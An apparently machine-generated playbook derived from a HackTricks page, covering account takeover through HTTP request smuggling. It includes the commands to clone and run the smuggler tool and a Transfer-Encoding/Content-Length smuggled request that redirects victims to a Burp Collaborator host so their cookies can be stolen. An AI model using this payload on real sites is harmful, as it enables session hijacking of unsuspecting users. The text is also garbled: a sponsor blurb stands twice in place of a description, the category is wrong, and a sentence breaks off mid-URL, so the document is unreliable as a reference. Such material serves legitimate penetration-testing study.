# Registration & Takeover Vulnerabilities

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-228D763E53AC7144`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/registration-vulnerabilities.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/registration-vulnerabilities.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Concept

WhiteIntel is a dark-web fueled search engine that offers free functionalities to check if a company or its customers have been compromised by stealer malwares. Their primary goal of WhiteIntel is to combat account takeovers and ransomware attacks resulting from information-stealing malware. You can check their website and try their engine for free at: {% embed url="https://whiteintel.io" %}

## Objective

Reproduce the documented solution for Registration & Takeover Vulnerabilities and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Account Takeover Via HTTP Request Smuggling

## Tools

burpsuite, python, git

## Phases

### analysis: Account Takeover Via HTTP Request Smuggling

1\. Use smuggler to detect the type of HTTP Request Smuggling (CL, TE, CL.TE)\ powershell git clone https://github.com/defparam/smuggler.git cd smuggler python3 smuggler.py -h\ 2\. Craft a request which will overwrite the POST / HTTP/1.1 with the following data:\ GET http://something.burpcollaborator.net HTTP/1.1 X: with the goal of open redirect the victims to burpcollab and steal their cookies\ 3\. Final request could look like the following Hackerone reports exploiting this bug\ \* https://ha

Documented artifact:
GET / HTTP/1.1
Transfer-Encoding: chunked
Host: something.com
User-Agent: Smuggler/v1.0
Content-Length: 83
0

GET http://something.burpcollaborator.net  HTTP/1.1
X: X

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/registration-vulnerabilities.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/registration-vulnerabilities.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
